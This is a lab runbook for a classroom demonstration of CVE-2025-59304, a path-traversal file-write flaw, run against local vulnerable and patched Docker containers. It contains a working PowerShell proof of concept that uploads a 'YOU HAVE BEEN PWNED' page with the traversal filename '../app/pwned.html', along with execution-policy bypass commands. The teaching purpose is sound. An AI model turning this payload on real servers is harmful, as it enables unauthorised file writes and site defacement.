# CVE-2025-59304 — Live Demo Runbook

Minimal steps to reproduce the exploit live and see it **in a browser**.
Terminal is only used to *fire* the attack; the payoff is the HTML page
that appears at `http://127.0.0.1:8080/pwned.html`.

---

## 1. One-time harness edit (already applied if `pwned.html` returns 404 today)

In `lab/server.ts`, right after `const app = express()`, add:

    app.use(express.static('/app'))

This lets files written outside `/tmp` become web-served, so the attacker's
HTML is visible in a browser instead of just showing up in `ls`.

Rebuild:

    cd c:\Users\Felipe\Desktop\EP_CYBER
    docker compose up -d --build

Verify both containers are healthy:

    Invoke-RestMethod http://127.0.0.1:8080/health     # vulnerable-50b23bbdf
    Invoke-RestMethod http://127.0.0.1:8081/health     # patched-7d8b972

---

## 2. Save `poc\poc.ps1`

    # EP2 — CVE-2025-59304 live demo (ASCII-only, projector-safe)
    # Authors: Rafael Lombardi, Bianca Galvao, Felipe Cordeiro (IME-USP 2026)
    # Based on DepthFirst Security public analysis (cited in report).

    $html = @"
    <!DOCTYPE html>
    <html><head><title>PWNED</title></head>
    <body style="font-family:monospace;background:#111;color:#f33;text-align:center;margin-top:180px">
      <h1 style="font-size:96px;margin:0">YOU HAVE BEEN PWNED</h1>
      <p style="font-size:28px;color:#eee">CVE-2025-59304 — arbitrary file write via path traversal</p>
      <p style="font-size:20px;color:#888">Written to: /app/pwned.html (escaped /tmp via ../)</p>
    </body></html>
    "@
    $html | Out-File -FilePath pwned.html -Encoding utf8 -NoNewline

    Write-Host "`n=== [1] VULNERABLE :8080 ===" -ForegroundColor Yellow
    Invoke-RestMethod -Method Post "http://127.0.0.1:8080/lab/cdn-fail?enabled=1" | Out-Null
    curl.exe -sS -X POST "http://127.0.0.1:8080/extensions" `
      -F "file=@pwned.html;filename=legit.html" `
      -F "filename=../app/pwned.html"
    docker exec swetrix-vulnerable-50b23bbdf sh -c "ls -la /app/pwned.html"

    Write-Host "`n=== [2] PATCHED :8081 (same payload) ===" -ForegroundColor Green
    Invoke-RestMethod -Method Post "http://127.0.0.1:8081/lab/cdn-fail?enabled=1" | Out-Null
    curl.exe -sS -X POST "http://127.0.0.1:8081/extensions" `
      -F "file=@pwned.html;filename=legit.html" `
      -F "filename=../app/pwned.html"
    docker exec swetrix-patched-7d8b972 sh -c "test -f /app/pwned.html && echo LEAKED || echo 'NOT FOUND -> patch worked'"
    docker exec swetrix-patched-7d8b972 sh -c "ls -lt /tmp/*.html 2>/dev/null | head -3"

    Invoke-RestMethod -Method Post "http://127.0.0.1:8080/lab/cdn-fail?enabled=0" | Out-Null
    Invoke-RestMethod -Method Post "http://127.0.0.1:8081/lab/cdn-fail?enabled=0" | Out-Null

---

## 3. Fire the attack (30 seconds)

    Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass -Force
    cd c:\Users\Felipe\Desktop\EP_CYBER\poc
    .\poc.ps1

Expected terminal output (shape, not literal):

    === [1] VULNERABLE :8080 ===
    {"receivedOriginalName":"../app/pwned.html","error":"Failed to upload extension to the CDN."}
    -rw-r--r-- 1 root root 282 ... /app/pwned.html      <- file escaped /tmp

    === [2] PATCHED :8081 (same payload) ===
    {"receivedOriginalName":"../app/pwned.html","error":"Failed to upload extension to the CDN."}
    NOT FOUND -> patch worked
    -rw-r--r-- 1 root root 282 ... /tmp/a3f8c2e1-....html   <- confined, uuid-named

---

## 4. ⭐ See it in the browser (this is the visual payoff)

**Open a normal browser (Chrome / Edge / Firefox) and load these URLs:**

| URL | Expected |
|---|---|
| `http://127.0.0.1:8080/pwned.html` | **"YOU HAVE BEEN PWNED"** in red on black — the attacker's HTML is now live |
| `http://127.0.0.1:8081/pwned.html` | `Cannot GET /pwned.html` — the patch held |

**Zoom:** press `Ctrl + +` twice (150%) so the text is readable from the back of the room.

**For a stronger side-by-side:** drag two browser windows onto the projector so they sit next to each other. Left = `:8080` (PWNED), right = `:8081` (404). That single frame tells the whole story.

**Optional but recommended:** turn Wi-Fi off before firing the PoC — proves the whole demo is local and offline.

---

## 5. Reset between runs

Remove the planted file so the next attempt starts from a clean 404:

    docker exec swetrix-vulnerable-50b23bbdf rm -f /app/pwned.html
    docker exec swetrix-patched-7d8b972 sh -c "rm -f /tmp/*.html"

Then reload both browser tabs — both should show "Cannot GET /pwned.html" again.

---

## 6. Cold start (if Docker is down or Wi-Fi was off)

    cd c:\Users\Felipe\Desktop\EP_CYBER
    docker compose up -d
    Invoke-RestMethod http://127.0.0.1:8080/health
    Invoke-RestMethod http://127.0.0.1:8081/health

Then continue from step 3.

---

## 7. Troubleshooting

| Symptom | Fix |
|---|---|
| `.\poc.ps1` blocked by execution policy | `powershell -ExecutionPolicy Bypass -File .\poc.ps1` |
| `:8080/pwned.html` returns 500 (not 200) | `express.static('/app')` didn't apply → `docker compose up -d --build` and re-check |
| `:8081/pwned.html` returns **200** | stale `/app/pwned.html` in the patched container → `docker exec swetrix-patched-7d8b972 rm -f /app/pwned.html`, refresh |
| Port 8080/8081 busy | `netstat -ano \| findstr :8080` → `Stop-Process -Id <PID> -Force`, or remap in `docker-compose.yml` |
| Accented characters look garbled (`conteÃºdo`) | the `.ps1` was saved as UTF-8 but read as CP1252 → re-save **without accents** (this file is already ASCII-only) |
| `docker exec` says "no such service" | use the **container name** with plain `docker logs`, not `docker compose logs` |

---

## 8. Pre-class 60-second checklist

- [ ] `docker compose up -d`, both `/health` green
- [ ] Browser tabs open: `:8080/pwned.html` and `:8081/pwned.html` — **both 404**
- [ ] Wi-Fi **off**
- [ ] Browser zoomed 150%, terminal font ≥ 18pt, light mode
- [ ] `.\poc.ps1` runs without asking for execution policy (run `Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass -Force` once at the start of the session)
- [ ] Backup video cued, not playing

Done. Fire `poc.ps1`, alt-tab to the browser, watch `:8080` flip from 404 to **YOU HAVE BEEN PWNED**, then point at `:8081` still showing 404.